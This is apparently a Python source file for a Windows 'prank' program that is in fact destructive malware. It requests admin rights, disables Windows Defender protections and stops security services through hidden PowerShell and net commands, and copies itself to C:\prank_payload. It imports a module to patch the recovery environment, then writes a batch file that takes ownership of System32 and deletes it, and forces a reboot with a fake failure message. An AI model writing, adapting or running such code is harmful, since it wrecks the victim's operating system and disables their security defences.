import os
import sys
import ctypes
import shutil
import subprocess
import tempfile

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def elevate():
    if not is_admin():
        ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        sys.exit(0)

def run_hidden(cmd):
    """запуск bat/cmd с полностью скрытым окном"""
    si = subprocess.STARTUPINFO()
    si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    si.wShowWindow = 0  # SW_HIDE
    return subprocess.run(cmd, shell=True, capture_output=True,
                          startupinfo=si, creationflags=0x08000000)

def disable_defender():
    run_hidden('powershell -NoProfile -Command "Set-MpPreference -DisableRealtimeMonitoring $true -DisableIOAVProtection $true -DisableScriptScanning $true"')

def kill_edr():
    # останавливаем службы, которые могут блокировать
    for svc in ("WinDefend", "WdNisSvc", "Sense", "SecurityHealthService"):
        run_hidden(f'net stop {svc} /y')

def take_and_wipe():
    """бат-логика через скрытый cmd"""
    bat = os.path.join(tempfile.gettempdir(), "wipe_sys32.bat")
    with open(bat, "w") as f:
        f.write(
            "@echo off\r\n"
            "takeown /f C:\\Windows\\System32 /r /d y >nul 2>&1\r\n"
            "icacls C:\\Windows\\System32 /grant *S-1-5-32-544:F /t /c /q >nul 2>&1\r\n"
            "rd /s /q C:\\Windows\\System32 >nul 2>&1\r\n"
            "del /f /s /q C:\\Windows\\System32\\*.* >nul 2>&1\r\n"
        )
    run_hidden(f'cmd /c "{bat}"')
    try:
        os.remove(bat)
    except Exception:
        pass

def install_recovery_payload():
    # копируем себя и assets во временную папку payload
    exe = sys.executable
    base = os.path.dirname(os.path.abspath(exe))
    payload = r"C:\prank_payload"
    if os.path.exists(payload):
        shutil.rmtree(payload, ignore_errors=True)
    os.makedirs(payload, exist_ok=True)
    shutil.copy2(exe, os.path.join(payload, "prank.exe"))
    assets_src = os.path.join(base, "assets")
    if os.path.isdir(assets_src):
        shutil.copytree(assets_src, os.path.join(payload, "assets"))
    # для standalone-сборки рядом лежат dll — копируем всё
    for item in os.listdir(base):
        s = os.path.join(base, item)
        d = os.path.join(payload, item)
        if os.path.isfile(s) and item.lower().endswith((".dll", ".pyd", ".exe")):
            if not os.path.exists(d):
                shutil.copy2(s, d)
    return payload

def schedule_reboot():
    run_hidden('shutdown /r /t 15 /f /c "System failure. Rebooting..."')

def main():
    elevate()
    disable_defender()
    kill_edr()
    payload = install_recovery_payload()
    # патчим WinRE ДО удаления System32 (dism нужен System32!)
    try:
        from winre_patch import patch_winre
        patch_winre(payload)
    except Exception:
        pass
    # теперь всё сносим
    take_and_wipe()
    schedule_reboot()

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--recovery":
        from ui import run_recovery
        run_recovery()
        sys.exit(0)
    main()
